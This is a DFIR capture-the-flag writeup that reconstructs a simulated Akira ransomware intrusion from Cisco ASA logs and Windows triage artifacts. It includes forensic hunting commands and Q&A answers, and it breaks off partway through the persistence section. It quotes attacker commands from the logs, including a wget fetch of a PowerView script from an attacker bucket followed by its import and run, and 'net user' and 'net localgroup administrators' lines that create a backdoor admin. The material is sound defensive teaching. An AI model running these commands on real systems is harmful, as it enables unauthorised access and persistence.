# 🦃 Turkey Triage — Null404 DFIR CTF Writeup

> **Scenario:** a small enterprise (*Rebel Alliance*, `rebelalliance.local`) is hit by a targeted intrusion that ends in **Akira ransomware** after data was exfiltrated to AWS S3.
> **Evidence:** a Cisco ASA log + four KAPE triage packages (DC01, SRV01, SRV02, WS01) + one extra `C` collection.
> **Objective:** reconstruct the attacker's playbook — VPN access → discovery → persistence → lateral movement → EDR killing (BYOVD) → exfiltration → ransomware.

<p align="center">
  <img src="evidence/meme_they_asked_us_to_investigate.gif" width="260" alt="They asked us to investigate">
</p>

Every answer below has the same structure so you can reuse it as a mini-playbook:

| Block | What it gives you |
|---|---|
| **Answer** | the flag / value |
| **Evidence** | screenshot from the triage package (all images are in [`evidence/`](evidence/)) |
| **Concept** | why the artifact exists and what it proves |
| **Manual method** | how to find it with nothing but a text viewer / Event Viewer |
| **FLARE VM tool** | the quickest tooling on a Windows 10 FLARE VM |
| **Pattern** | what to recognise next time |

---

## 📑 Table of contents

1. [Environment & evidence](#1--environment--evidence)
2. [Analysis setup & time handling](#2--analysis-setup--time-handling)
3. [Attack summary](#3--attack-summary)
4. [Initial Access (Q1–Q7)](#4--initial-access)
5. [Discovery (Q1–Q6)](#5--discovery)
6. [Persistence (Q1–Q7)](#6--persistence)
7. [Lateral Movement (Q1–Q5)](#7--lateral-movement)
8. [Defense Evasion (Q1–Q5)](#8--defense-evasion)
9. [Impact / Ransomware Deployment (Q1–Q7)](#9--impact--ransomware-deployment)
10. [Collection / Exfiltration (Q1–Q9)](#10--collection--exfiltration)
11. [Master timeline](#11--master-timeline-utc)
12. [IOCs](#12--iocs)
13. [MITRE ATT&CK mapping](#13--mitre-attck-mapping)
14. [Detections & lessons learned](#14--detections--lessons-learned)
15. [Quick answer sheet](#15--quick-answer-sheet)

---

## 1. 🌐 Environment & evidence

![Network diagram](evidence/00_network_diagram.png)
*Rebel Alliance network: Cisco ASA (public IP 198.51.100.20, VPN pool 192.168.20.0/24) in front of DC01, SRV01, SRV02 and WS01.*

| Host | IP | Role |
|---|---|---|
| `Rebel-DC01` | 10.5.10.10 | Domain controller (also the AAA server the ASA authenticates VPN users against) |
| `Rebel-SRV01` | 10.5.10.22 | File server (`\\rebel-SRV01.rebelalliance.local\Share`) |
| `Rebel-SRV02` | 10.5.10.23 | Server (hosts `\AdminTools` and `\FileShare`) |
| `Rebel-WS01` | 10.5.10.30 | User workstation |
| Cisco ASA | 198.51.100.20 | SSL VPN gateway, **no MFA** |

> ℹ️ The CTF text gives a different IP list for some hosts; the diagram and the host logs (`10.5.10.22/.23/.30/.10`) agree with each other, so those are the values used in this writeup.

### Triage package layout

![Triage package layout](evidence/00_triage_package_layout.png)
*`Turkey Triage\Turkey Triage\` — one KAPE zip + extracted folder per host, plus `cisco-asa.log`.*

![C folder](evidence/00_triage_C_folder.png)
*An additional `Turkey Triage\C\` collection (used for the Defense Evasion section).*

The folder names carry the **collection time (UTC)**:

| Host | Triage folder | Collected |
|---|---|---|
| DC01 | `2026-11-06T041728_DC01` | 2026-11-06 04:17:28 |
| SRV02 | `2026-11-06T041803_SRV02_23` | 2026-11-06 04:18:03 |
| SRV01 | `2026-11-06T041847_SRV01_22` | 2026-11-06 04:18:47 |
| WS01 | `2026-11-06T042759_WS01` | 2026-11-06 04:27:59 |

Anything the attacker did **after** those times is not in the package, so the collection times are a hard upper bound for the Nov 6 events.

### Artifacts available
MFT • Prefetch • EVTX (Security, System, Sysmon, PowerShell/Operational, Defender, TerminalServices-*) • Browser history • Amcache / ShimCache • Registry hives (SAM, SYSTEM, SOFTWARE, NTUSER.DAT) • Scheduled tasks • Services • Jump Lists / Recent files • PSReadLine history • AnyDesk traces.

---

## 2. 🛠️ Analysis setup & time handling

**Windows 10 FLARE VM toolbox used / recommended**

| Task | Tool | Typical command |
|---|---|---|
| Read the ASA text log | klogg / Notepad++ / PowerShell `Select-String` | `Select-String .\cisco-asa.log -Pattern '113005'` |
| Event logs (GUI) | Windows Event Viewer → *Open Saved Log* | filter by Event ID |
| Event logs (bulk, timeline) | **EvtxECmd** + **Timeline Explorer** (Eric Zimmerman) | `EvtxECmd.exe -d <logs dir> --csv <out> --csvf evtx.csv` |
| Event logs (scripted) | `Get-WinEvent` | `Get-WinEvent -Path .\Security.evtx -FilterXPath "*[System[EventID=4720]]"` |
| MFT | **MFTECmd** + Timeline Explorer | `MFTECmd.exe -f '$MFT' --csv <out> --csvf mft.csv` |
| Registry (UserAssist, BAM, SAM) | **Registry Explorer** | load `NTUSER.DAT` / `SYSTEM` |
| Amcache | **AmcacheParser** | `AmcacheParser.exe -f Amcache.hve --csv <out>` |
| Prefetch | **PECmd** | `PECmd.exe -d <Prefetch dir> --csv <out>` |
| Hashing / reputation | `Get-FileHash`, VirusTotal | `Get-FileHash -Algorithm SHA256 <file>` |
| Triage collection (how the data was made) | KAPE | — |

### ⏱️ Time handling — read this before comparing screenshots

* **Windows Event Viewer converts times to the analyst's local zone.** In my screenshots the viewer is on **UTC+05:30**, so `06-11-2026 07:47:14` in the grid is **02:17:14 UTC**. The **XML view** (`SystemTime="…Z"`) and Sysmon's `UtcTime` field are already UTC — that is why the answers match those and not the grid.
* **ASA log timestamps are `-05:00`** (US Eastern). `2026-11-04T21:07:07-05:00` = `2026-11-05 02:07:07 UTC`.
* The CTF asks for **UTC** in every `YYYY-MM-DD HH:MM:SS` answer.

> **Pattern:** *Always open the XML view (or the `UtcTime` field) before you trust a time in the Event Viewer grid.* 5:30 of drift is the most common reason an answer is "almost right".

---

## 3. 🧭 Attack summary

```
 Internet ─► Cisco ASA (SSL VPN, no MFA)
              │  password guessing on AD user "Gilles" → success
              ▼
 VPN IP 192.168.20.10 ──RDP──► SRV01 ──► share discovery (PowerView ShareFinder), creds.txt
              │
              ├─► creates backdoor account Jeffrey.Adams (domain) + local "Jeffrey" (SRV01, WS01)
              ├─► installs AnyDesk renamed C:\ProgramData\Microsoft_ADsk.exe (DC01, WS01)
              ├─► BYOVD: signed vulnerable driver + PCManager.exe kills Defender / Elastic EDR
              ├─► rclone (renamed mrc.exe) copies \\rebel-SRV01\Share → AWS S3 "bigmac"
              └─► win.exe (Akira) pushed via AnyDesk → executed from \\10.5.10.30\c$ → *.akira
```

### Kill chain at a glance

![Full attack kill chain](evidence/00_killchain_timeline.png)
*Seven phases from VPN password guessing to Akira encryption, with key UTC times, indicators and ATT&CK IDs. Phases overlap in time; the Defense Evasion events come from the 2026-11-26 `C` collection.*

### Full incident narrative

Between **Nov 4 and Nov 6, 2026** an operator working from a Linux host (workstation name **`kali`**, VPN client *OpenConnect*) guessed the password of the AD user **Gilles** and logged in to the **Cisco ASA SSL VPN** (no MFA) from **198.51.100.7**, receiving the internal address **192.168.20.10**. They RDP'd into **REBEL-SRV01** (first RDP records 2026-11-06 01:03:05 UTC), downloaded a PowerView *ShareFinder* script from their own **AWS S3 bucket** (Defender flagged it as `Trojan:PowerShell/PowSploit!MTB`), enumerated shares with `Invoke-ShareFinder -CheckShareAccess` and opened **`\\10.5.10.23\AdminTools\creds.txt`**; from then on they operated as **`domainadmin`**. For persistence they created the domain account **`Jeffrey.Adams`** and a local admin **`Jeffrey`** (password `Coffe4life`) and installed **AnyDesk** under the disguised name **`C:\ProgramData\Microsoft_ADsk.exe`**, which also exposed their real IP **71.205.100.56**. They staged **rclone** renamed `mrc.exe` (copied into `System32` at 02:54:49 UTC) and — after a typo-ridden first attempt — copied **`\\rebel-SRV01.rebelalliance.local\Share`** to the S3 bucket `bigmac.bkt`. Security tooling was blinded with a **BYOVD** attack (service `HNOs2Ec` + loader `PCManager.exe`) that killed **`msmpeng.exe`** (Defender) and crashed the **Elastic Endpoint** service (those events are dated 2026-11-26 in the extra `C` collection). Finally the Akira binary **`win.exe`** (6,239,893 bytes) was pushed to WS01 through AnyDesk (finished **03:28:47 UTC**) and launched from **`\\10.5.10.30\c$\ProgramData\win\win.exe`**; the first `.akira` file appeared on **SRV02 at 03:33:04 UTC** and ransom notes (`akira_readme.txt`) were dropped across the environment, including DC01.

---

## 4. 🚪 Initial Access

<p align="center">
  <img src="evidence/meme_i_bet_i_can_solve_this_tonight.gif" width="260" alt="I bet I can solve this tonight">
</p>

### 📖 Concept
The Cisco ASA terminates the SSL VPN and authenticates users against **DC01 (10.5.10.10)** — the ASA log therefore records every authentication attempt (`%ASA-6-113004/113005`), the policy applied, the **client type**, the **VPN pool address** assigned, and the **session duration**. With **no MFA**, a guessed password is all an attacker needs. This is **T1133 External Remote Services + T1110 Password Guessing + T1078 Valid Accounts**.

### 🔎 Findings
| # | Area | Finding |
|---|---|---|
| 1 | Source | `198.51.100.7` repeatedly failed then succeeded against the SSL VPN |
| 2 | Account | `Gilles` (AD account) — failed password attempts followed by success |
| 3 | Client | *AnyConnect-compatible OpenConnect VPN Agent v9.21-5* (open-source client, not Cisco's) |
| 4 | Internal IP | `192.168.20.10` from pool `VPN_Clients` |
| 5 | Sessions | Nov 4: 1h37m45s • Nov 5: 1h02m30s • Nov 5: 1h29m44s — all ended by **idle timeout** |
| 6 | Appliance | No evidence the ASA itself was compromised → no rebuild justified on this evidence |

![IA summary](evidence/IA_summary_table.png)
*My summary table for the Initial Access phase.*

### 📝 Initial Access — full narrative

Analysis of `cisco-asa.log` identified **198.51.100.7** as a suspicious external address repeatedly attempting to authenticate to the SSL VPN as the Active Directory account **Gilles**. The log shows several `113005 … Invalid password` rejections (Nov 4, and again on Nov 5) followed by `113004 … Successful`, which indicates the attacker guessed or obtained a valid password; the VPN had **no MFA** to stop them. After authenticating on **Nov 4**, the ASA assigned the session the internal pool address **192.168.20.10** (`722051` / `737026` / `109207`), and the client identified itself as **AnyConnect-compatible OpenConnect VPN Agent v9.21-5** — an open-source, Linux-oriented client rather than the corporate agent. Gilles had three recorded sessions (Nov 4: **1h37m45s**, Nov 5: 1h02m30s and 1h29m44s), the longest ending by **idle timeout**. A separate login by the **local** ASA account `user` (from `198.51.100.5`, a different group policy) was identified as unrelated. The evidence supports a **compromised VPN account** (valid-account abuse) but **not** a compromise of the Cisco ASA itself — it only relayed a legitimate-looking login — so a full appliance rebuild is not justified on the available evidence; the priorities are resetting Gilles' credentials, enforcing MFA and tracing what that account did next (Discovery).

---

### Q1 — Which IP fails to log in multiple times to the SSL VPN?
**Answer:** `198.51.100.7`

![Failed VPN logins](evidence/IA_q1_q2_failed_then_successful_vpn_login.png)
*Two `AAA user authentication Rejected : reason = Invalid password … user = Gilles : user IP = 198.51.100.7` lines one second apart (red box), then a success a few minutes later.*

* **Concept:** the ASA writes a syslog message for each AAA failure. `%ASA-6-113005` = *AAA user authentication Rejected* and includes the reason, the AAA server (`10.5.10.10` = DC01) and the **source IP**.
* **Manual method:** open `cisco-asa.log`, search `Rejected`, read the `user IP =` field, count by IP.
* **FLARE VM tool:** klogg (fast on large logs) or PowerShell:
  ```powershell
  Select-String .\cisco-asa.log -Pattern '113005' |
    ForEach-Object { if ($_ -match 'user IP = (\S+)') { $Matches[1] } } |
    Group-Object | Sort-Object Count -Descending
  ```
* **Pattern:** *one external IP with several `113005 … Invalid password` lines on one username = guessing/spraying.* Check the same IP for a later `113004 … Successful`.

### Q2 — Did they successfully log in to any account?
**Answer:** `Gilles`

![Successful login](evidence/IA_q1_q2_failed_then_successful_vpn_login.png)
*After the rejections: `%ASA-6-113004 AAA user authentication Successful : server = 10.5.10.10 : user = Gilles`, followed by `113009` (default group policy retrieved), `113008` (transaction ACCEPT) and `113039` (AnyConnect parent session started).*

![Gilles session lifecycle](evidence/IA_q2_gilles_vpn_session_lifecycle.png)
*The same user/IP pair shown through the whole session lifecycle (setup → idle timeout → teardown).*

![Nov 5 second login](evidence/IA_q2_nov5_second_login_and_client_type.png)
*A later login by the same user/IP: `2026-11-05T22:27:49-05:00` (= **2026-11-06 03:27:49 UTC**) — `113039` parent session started, `722051` assigns `192.168.20.10`, `722055` shows the OpenConnect client. That is about 30 seconds before the AnyDesk file offer on WS01 (03:28:20), i.e. a VPN session was live while the ransomware was being staged.*

* **Concept:** a *Rejected → Successful* sequence for the **same user and same source IP** is the signature of a successful guess. Because the AAA server is the DC, `Gilles` is a **domain account** — one compromised VPN password becomes a foothold inside the AD environment.
* **Manual method:** search `Gilles`, read the sequence `113005 … 113005 … 113004 … 113008 … 113039`.
* **FLARE VM tool:** klogg highlight on the IP; or `Select-String 'Gilles'`.
* **Pattern:** `113004` right after `113005`s from the same IP = **compromised credential**. Immediate response: reset the password, kill the session, review what that account touched.

### Q3 — Which user logged in to the SSL VPN with a local account instead of AD?
**Answer:** `user`

![Local account user](evidence/IA_q3_local_account_user_vpn.png)
*`Group <GroupPolicy_CSC_VPN> User <user> IP <198.51.100.5>` — different group policy and a different source IP from the attacker; connection lines show `(LOCAL\user)`.*

![User pool reuse](evidence/IA_q3_user_session_192_168_20_10_reuse.png)
*The local user was also handed `192.168.20.10` — the same pool address the attacker received earlier.*

* **Concept:** AD users show `server = 10.5.10.10` in the `1130xx` AAA messages; **local ASA accounts** appear as `LOCAL\<name>` in connection records and use a different tunnel group/policy (`GroupPolicy_CSC_VPN` vs `DfltGrpPolicy`). Different IP (`.5` vs `.7`), different policy, different client → not part of the attack, as the question states.
* **⚠️ Pitfall:** VPN pool addresses are **recycled** (`IPAA … Freeing local pool VPN_Clients address 192.168.20.10`). `192.168.20.10` belongs to Gilles/the attacker **only for that session window** — always pivot on *IP + timestamp*, never IP alone.
* **Manual method:** search `LOCAL\` and `GroupPolicy_CSC_VPN`.
* **FLARE VM tool:** klogg / `Select-String 'LOCAL\\'`.
* **Pattern:** local-auth VPN accounts don't go through the DC → they have no AD logging at all; flag them as a hygiene issue.

### Q4 — Which IP was assigned to the attacker's SSL VPN session on 11-04?
**Answer:** `192.168.20.10`

![Assigned IP](evidence/IA_q4_assigned_vpn_ip.png)
*`%ASA-5-722051 … User <Gilles> IP <198.51.100.7> IPv4 Address <192.168.20.10> … assigned to session` (red box) and `IPAA … Client assigned 192.168.20.10 from local pool VPN_Clients`.*

* **Concept:** the ASA allocates an inside address from the VPN pool (`192.168.20.0/24`). That address is what internal hosts see as the source of the attacker's traffic.
* **Pivot trick:** `737026` (IPAA – *Client assigned … from local pool*) has no username, but it shares the **`Session=0x…` ID** with `109207`/`109210` (UAUTH – *User=Gilles, Assigned IP=…*). Match the session ID to link the address to the user.
* **Manual method:** search `722051` (or `Assigned IP=`) within the Gilles session.
* **FLARE VM tool:** klogg / `Select-String '722051'`.
* **Pattern:** `722051` / `737026` / `109210` = **public IP ↔ VPN inside IP mapping**. Use it to translate between ASA logs and internal logs (`192.168.20.x` in firewall/Sysmon/RDP logs).

### Q5 — What was the longest SSL VPN session by the attacker?
**Answer:** `1h:37m:45s`

![Session duration](evidence/IA_q5_session_duration.png)
*`%ASA-4-113019 … Username = Gilles, IP = 198.51.100.7, Session disconnected. Session Type: SSL, Duration: 1h:37m:45s … Reason: Idle Timeout`.*

| Date | Duration |
|---|---|
| Nov 4 | **1h:37m:45s** |
| Nov 5 | 1h:02m:30s |
| Nov 5 | 1h:29m:44s |

* **Concept:** `113019` is written when a session ends and contains its total duration, bytes and **disconnect reason**. `Idle Timeout` means the operator walked away rather than logging off cleanly.
* **Manual method:** search `113019` + `Gilles`, compare the `Duration` fields.
* **FLARE VM tool:** PowerShell to extract and sort:
  ```powershell
  Select-String .\cisco-asa.log -Pattern '113019.*Gilles' |
    ForEach-Object { if ($_ -match 'Duration: (\S+),') { $Matches[1] } }
  ```
* **Pattern:** compare `113019` durations per user to size the dwell time and to line up VPN windows with host activity.

### Q6 — Should the full Cisco ASA appliance be considered compromised and rebuilt?
**Answer:** `False`

![Network context](evidence/IA_q6_network_diagram_context.png)
*The ASA is the entry point, but it is only the transport — the weakness is credential-only VPN access.*

**Why not (based on the evidence available):**
1. **The access path is credential abuse, not exploitation.** Failed password → successful password, through a standard AnyConnect-compatible client, using a legitimate AD account. No exploit/crash/unexpected-reload indicators.
2. **The device behaved normally in the log:** expected AAA flow (DC01), normal group-policy/DAP/IPAA processing, routine management/NTP-style connections.
3. **Nothing indicates a change to the appliance** in what was reviewed (no unknown admin logins, no configuration-change messages).
4. **The real defect is design:** *no MFA*, no lockout/throttling that stopped guessing, a weak password on `Gilles`.

**What would turn this into `True`:** unknown admin/ASDM/SSH logins, configuration-change events (`%ASA-5-111008/111010` by an unexpected user), new local users or tunnel groups, image/boot changes or unexpected reloads, or outbound connections initiated by the ASA itself to unknown hosts.

**Right-sized response:** reset `Gilles` (and anything reachable from creds seen later), enforce MFA, add VPN lockout / geo restrictions, review ASA admin accounts and config vs. baseline. A rebuild is only justified if a config/firmware integrity check fails.

> **Caveat:** the triage contains **only the syslog**, not the ASA config or flash. So the honest wording is *"no evidence of ASA compromise"*, not *"proven clean"*.
* **Pattern:** *separate "attacker used a device" from "attacker owns the device".*

### Q7 — What client type does the attacker's SSL VPN session show?
**Answer:** `AnyConnect-compatible OpenConnect VPN Agent v9.21-5`

![Client type](evidence/IA_q7_client_type.png)
*`%ASA-6-722055 … User <Gilles> IP <198.51.100.7> Client Type: AnyConnect-compatible OpenConnect VPN Agent v9.21-5` (red box).*

* **Concept:** `722055` records the VPN client string. **OpenConnect** is the open-source, Linux-first AnyConnect-compatible client; a corporate deployment would normally report *Cisco AnyConnect VPN Agent for Windows x.y.z*. It lines up with the leaked workstation name `kali` found in Discovery Q2.
* **Manual method:** search `722055` / `Client Type`.
* **FLARE VM tool:** klogg / `Select-String '722055'`.
* **Pattern:** baseline the allowed client strings; *any* `OpenConnect`, `curl`, or unusual OS string is a hunting lead.


### 🐧 Bonus — the same Initial Access hunt from Kali/Linux

```bash
# Q1: which IP keeps failing?  (count rejected logins per source IP)
grep "113005" cisco-asa.log | grep -oP 'user IP = \K\S+' | sort | uniq -c | sort -rn

# Q2: did that IP/user succeed?
grep -E "113004|113008|113039" cisco-asa.log | grep "Gilles"

# Q4: inside IP assigned (then match the Session=0x… ID)
grep -E "722051|737026|109207" cisco-asa.log

# Q5: session durations for the user
grep "Session disconnected" cisco-asa.log | grep "Gilles"

# Q7: client type
grep "722055" cisco-asa.log | grep "Gilles"
```
> Always re-check the **timestamp offset** (`-05:00`) and keep the *user name* spelled exactly as in the log (`Gilles`, not "Gillis").

---

## 5. 🔭 Discovery

### 📖 Concept
With a VPN foothold the attacker has an internal address (`192.168.20.10`) and valid AD credentials. Next they **RDP to a server**, **look for file shares** and **hunt for credentials in files**. Windows leaves evidence in several places:
* **Security 4624** — logon details, including the **client's workstation name** when NTLM is used.
* **Windows Defender/Operational 1116/1117** — detections of the tooling they dropped.
* **PowerShell 4104 (script-block logging)** — the *full text* of scripts and commands.
* **PSReadLine `ConsoleHost_history.txt`** — everything typed in the PowerShell console.
* **Sysmon 1** — process creation with the full command line (e.g. `notepad.exe \\10.5.10.23\AdminTools\creds.txt`).

### 🔎 Findings
| # | Finding |
|---|---|
| 1 | First RDP target: **REBEL-SRV01**; first RDP records from `198.51.100.7` at 2026-11-06 01:03:05 UTC |
| 2 | NTLM logon exposes the attacker workstation name: **kali** |
| 3 | Defender flagged `C:\ProgramData\ISF.ps1` as **Trojan:PowerShell/PowSploit!MTB** |
| 4 | Share enumeration: `Invoke-ShareFinder -CheckShareAccess` (script pulled from the attacker's S3 bucket) |
| 5 | The script's header credits **psreflect** (`github.com/mattifestation/psreflect`) |
| 6 | The attacker opened **`\\10.5.10.23\AdminTools\creds.txt`** |

The attacker's PowerShell history shows the whole discovery phase in their own words (typos included — a human was at the keyboard):

![Console history](evidence/DISC_q4_consolehost_history_commands.png)
*Defender real-time monitoring disabled (three misspelled attempts first), account creation, `wget …/ISF.ps1`, `Import-Module .\ISF.ps1`, `Invoke-ShareFinder -CheckShareAccess`, `cd \\rebel-SRV02…\FileShare`.*

---

### Q1 — Which host did the attacker RDP to first?
**Answer:** `REBEL-SRV01`

![First RDP host](evidence/DISC_q1_first_rdp_host_srv01.png)
*EvtxECmd output loaded in Timeline Explorer and filtered on `198.51.100.7`: `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS` records on **rebel-SRV01**, earliest `2026-11-06 01:03:05`.*

* **Concept:** every host that accepted an RDP session records it independently. "First" means *earliest timestamp across all four hosts*, so you must look at **all** of them and compare.
* **Manual method:** on each host open `Security` (4624 logon type **10**/**7**), `TerminalServices-RemoteConnectionManager/Operational` (**1149**), `TerminalServices-LocalSessionManager/Operational` (**21/22/25**) and `RdpCoreTS`; filter by the attacker IP; take the earliest.
* **FLARE VM tool:** `EvtxECmd.exe -d <logs> --csv out` for every host → merge in **Timeline Explorer** → filter `198.51.100.7` → sort by *Time Created*.
* **Pattern:** *the host with the earliest RDP record from the attacker IP is the beachhead; later hosts are lateral movement.* Note the host logs show the attacker's **public** IP, so pivot on both `198.51.100.7` and `192.168.20.10`.

### Q2 — The lateral movement leaked the attacker's hostname. What is it?
**Answer:** `kali`

![Kali workstation name](evidence/DISC_q2_kali_workstation_name.png)
*Event 4624 on SRV01: Account `rebelalliance\domainadmin`, **Workstation Name: kali**, Source Network Address `198.51.100.7`, Logon Process `NtLmSsp`, package NTLM V2.*

* **Concept:** with NTLM authentication the client sends its **NetBIOS computer name** and Windows stores it in the 4624 `WorkstationName` field. Kali's default hostname is `kali`, matching the OpenConnect (Linux) VPN client from Initial Access Q7. The same event also shows the attacker was already using the **`domainadmin`** account.
* **Manual method:** Security log → Event ID 4624 → Details → *Network Information → Workstation Name*, with *Source Network Address* = attacker IP.
* **FLARE VM tool:** Event Viewer (Filter Current Log → 4624) or `Get-WinEvent -FilterXPath "*[System[EventID=4624]]"` then grep the IP.
* **Pattern:** a workstation name that isn't in your asset inventory (`kali`, `parrot`, `DESKTOP-XXXX`) on a remote logon = attacker tooling.

### Q3 — What did Defender show as the "Threat" for the share-enumeration script?
**Answer:** `Trojan:PowerShell/PowSploit!MTB`

![Defender detection](evidence/DISC_q3_defender_powsploit.png)
*Defender Operational **Event 1117**: Name `Trojan:PowerShell/PowSploit!MTB`, Severity Severe, Path `file:_C:\ProgramData\ISF.ps1`, Detection Source *Real-Time Protection*, Process `powershell.exe`, Action *Quarantine* (log time 06:46:12 local = 01:16:12 UTC).*

* **Concept:** `1116` = malware detected, `1117` = remediation action taken. The 1117 body names the threat, the file path and the process that touched it. `PowSploit` points at PowerSploit (the PowerView lineage); the `!MTB` suffix marks a generic, machine-learning-style Defender detection.
* **Manual method:** `Microsoft-Windows-Windows Defender%4Operational.evtx` → filter Event IDs **1116, 1117** → read *Name* / *Path*.
* **FLARE VM tool:** Event Viewer / `Get-WinEvent -Path ...Defender%4Operational.evtx -FilterXPath "*[System[EventID=1117]]" | fl Message`.
* **Pattern:** Defender detections of *tools* (not payloads) tell you **what the attacker tried and when**, even when the file was quarantined. Pair with `5001/5007` (real-time protection disabled / config changed) and `Set-MpPreference` in 4104.

### Q4 — What PowerShell cmdlet and parameters enumerated shares?
**Answer:** `Invoke-ShareFinder -CheckShareAccess`

![Script block 4104](evidence/DISC_q4_scriptblock_invoke_sharefinder.png)
*PowerShell **Event 4104**, "Creating Scriptblock text": `Invoke-ShareFinder -CheckShareAccess` (red box).*

![History vs 4104](evidence/DISC_q4_note_history_vs_4104.png)
*Why the command wasn't in the SRV01 4104 export: that export stops at `Import-Module .\ISF.ps1` (06:46:14 local); the command shows up in the PSReadLine history and in 4104 events from **SRV02**.*

* **Concept:** `Invoke-ShareFinder` is a **PowerView** function: it enumerates computers in the domain and lists their SMB shares; **`-CheckShareAccess`** keeps only shares the current user can read. The script was fetched from the attacker's S3 bucket (`…/bigmac.io/ISF.ps1`), the **same bucket** later used for `PCManager.zip` and `mrc.zip`. Defender quarantining `ISF.ps1` on SRV01 (Q3) is the likely reason it was re-run elsewhere.
* **Manual method:** 4104 events (`Microsoft-Windows-PowerShell/Operational`) → search `ShareFinder`; cross-check `ConsoleHost_history.txt` under `AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\`.
* **FLARE VM tool:** `Get-WinEvent -Path *PowerShell%4Operational.evtx -FilterXPath "*[System[EventID=4104]]" | ? Message -match 'ShareFinder'`; Notepad++ for the history file.
* **Pattern:** `wget <url> -OutFile x.ps1` → `Import-Module .\x.ps1` → `Invoke-<Something>` = download-and-run tradecraft; **both** script-block logs and PSReadLine are worth collecting.

### Q5 — Which GitHub repo is named in the script comment?
**Answer:** `https://github.com/mattifestation/psreflect`

![psreflect comment](evidence/DISC_q5_psreflect_github_comment.png)
*Script block "1 of 3": header comment *"Implementation of Sharefinder that utilizes https://github.com/mattifestation/psreflect to stay off of disk. By @harmj0y"*, followed by `function New-InMemoryModule` (event from `rebel-SRV02`, logged 08:14:42 local = 02:44:42 UTC).*

* **Concept:** 4104 logs the **entire script, comments included**, split into numbered chunks ("1 of 3"). The `psreflect` helper (`New-InMemoryModule`) builds modules in memory — hence "stay off of disk".
* **Manual method:** open the first chunk of the script block and read the comment header.
* **FLARE VM tool:** Event Viewer; or export with `wevtutil qe … /f:xml` and search for `github.com`.
* **Pattern:** *comments in logged scripts are free attribution* — author handles, repos, even internal notes.

### Q6 — Which file may have stored additional credentials?
**Answer:** `\\10.5.10.23\AdminTools\creds.txt`

![creds.txt in Sysmon](evidence/DISC_q6_creds_txt_sysmon.png)
*Sysmon **Event 1** on rebel-SRV01 (rule *T1083 File and Directory Discovery*): `"C:\Windows\system32\NOTEPAD.EXE" \\10.5.10.23\AdminTools\creds.txt`, current directory `\\10.5.10.23\AdminTools\`, user `rebelalliance\Gilles`, UtcTime `2026-11-06 01:46:51`.*

* **Concept:** process-creation events keep the **full command line**, so a UNC path passed to `notepad.exe` reveals exactly which file the operator opened. `10.5.10.23` is SRV02. The file was later **encrypted** (`creds.txt.akira` in `\AdminTools`, see Impact Q2) — a good example of data-theft prep followed by impact on the same file.
* **Manual method:** Sysmon `Operational` → Event 1 → search `\\` and `.txt`; support with `RecentDocs`/Jump Lists in `NTUSER.DAT`.
* **FLARE VM tool:** EvtxECmd + Timeline Explorer filtered on `NOTEPAD.EXE`.
* **Pattern:** `notepad.exe \\server\share\creds|pass|vpn|backup*.txt` = credential hunting. Anything the operator opened is also a likely **credential exposure** to remediate.

---

## 6. 🕳️ Persistence

### 📖 Concept
Persistence = making sure access survives a password reset or a VPN cut. This attacker used three layers:
1. **A new domain account** `Jeffrey.Adams` (created on DC01 by `domainadmin`) and a **local account `Jeffrey`** on SRV01/WS01, added to local **Administrators**.
2. **AnyDesk**, installed as **`C:\ProgramData\Microsoft_ADsk.exe`** — a renamed remote-management tool that survives VPN removal.
3. Credentials harvested earlier (`domainadmin`) were used to do all of it.

Key artifacts: **Security 4720** (account created), **4732** (member added to a local group), **Sysmon 1** (command lines/hashes), **Amcache** (SHA1, binary type), PSReadLine history.

### 🔎 Findings
| # | Finding |
|---|---|
| 1 | Domain backdoor account: **Jeffrey.Adams** (4720, DC01, by `domainadmin`) |
| 2 | RMM installer SHA1: `67C0A8C51FD7007D08BDC40C3B55CC18BAE17D76` |
| 3 | Password set: **`Coffe4life`** (sic) |
| 4 | AnyDesk version **9.8.3**, 32-bit (`pe32_i386`) |
| 5 | SRV01: backdoor added to local Administrators at **02:32:43 UTC** |
| 6 | WS01: backdoor account created at **03:15:03 UTC** |

---

### Q1 — Which domain account did the attacker create for persistence?
**Answer:** `Jeffrey.Adams`

![Event 4720](evidence/PERS_q1_event4720_jeffrey_adams.png)
*DC01 Security **Event 4720 – A user account was created**: Subject `domainadmin`, New Account `Jeffrey.Adams` (SID `…-1117`), logged 07:47:14 local = **02:17:14 UTC**.*

* **Concept:** only a DC records domain account creation. The *Subject* is who did it (`domainadmin`, SID `…-1105`); the *New Account* is the backdoor.
* **Manual method:** DC01 `Security.evtx` → Event ID **4720** → read *Subject* and *SAM Account Name*.
* **FLARE VM tool:** Event Viewer filter `4720`; or `Get-WinEvent -FilterXPath "*[System[EventID=4720]]"`. Also check **4722** (enabled), **4728/4732/4756** (group adds) around the same time.
* **Pattern:** `4720` on a DC by an unexpected subject (or outside change windows) = backdoor account. The *name* often mimics a real employee (`First.Last`).

### Q2 — On DC01, what is the SHA1 of the remote-management tool installer?
**Answer:** `67C0A8C51FD7007D08BDC40C3B55CC18BAE17D76`

![AnyDesk Sysmon event](evidence/PERS_q2_q4_anydesk_sysmon_sha1_version.png)
*Sysmon **Event 1** on rebel-DC01 (07:42:02 local = 02:12:02 UTC): file version `9.8.3`, Product *AnyDesk*, Company *AnyDesk Software GmbH*, **Image `C:\ProgramData\Microsoft_ADsk.exe`**, user `rebelalliance\domainadmin`, `SHA1=67C0A8C5…E17D76`.*

* **Concept:** Sysmon records the file hashes at process start. Note the **mismatch**: the file is called `Microsoft_ADsk.exe` but its *PE metadata* says AnyDesk — a masquerading give-away.
* **Manual method:** Sysmon `Operational` on DC01 → Event 1 → search `ProgramData` / `AnyDesk` → copy the `Hashes` field.
* **FLARE VM tool:** EvtxECmd → Timeline Explorer; or **AmcacheParser** (Amcache stores the SHA1 as `FileId`) and pivot the SHA1 on VirusTotal.
* **Pattern:** `OriginalFileName/Product ≠ Image name` (or a signed vendor binary in `C:\ProgramData`) = renamed tool. Hash it and pivot.

### Q3 — What password was set for the backdoor account?
**Answer:** `Coffe4life`

![net user password](evidence/PERS_q3_net_user_password_history.png)
*PSReadLine history: `net user "Jeffrey" "Coffe4life" /add` followed by `net localgroup administrators "Jeffrey" /add`.*

* **Concept:** passwords passed on a command line are stored in clear text in several artifacts — PSReadLine history, Sysmon 1, 4688 (with command-line auditing) and 4104. Event logs for account creation (4720/4723/4724) **never** contain the password, so the command line is the only source.
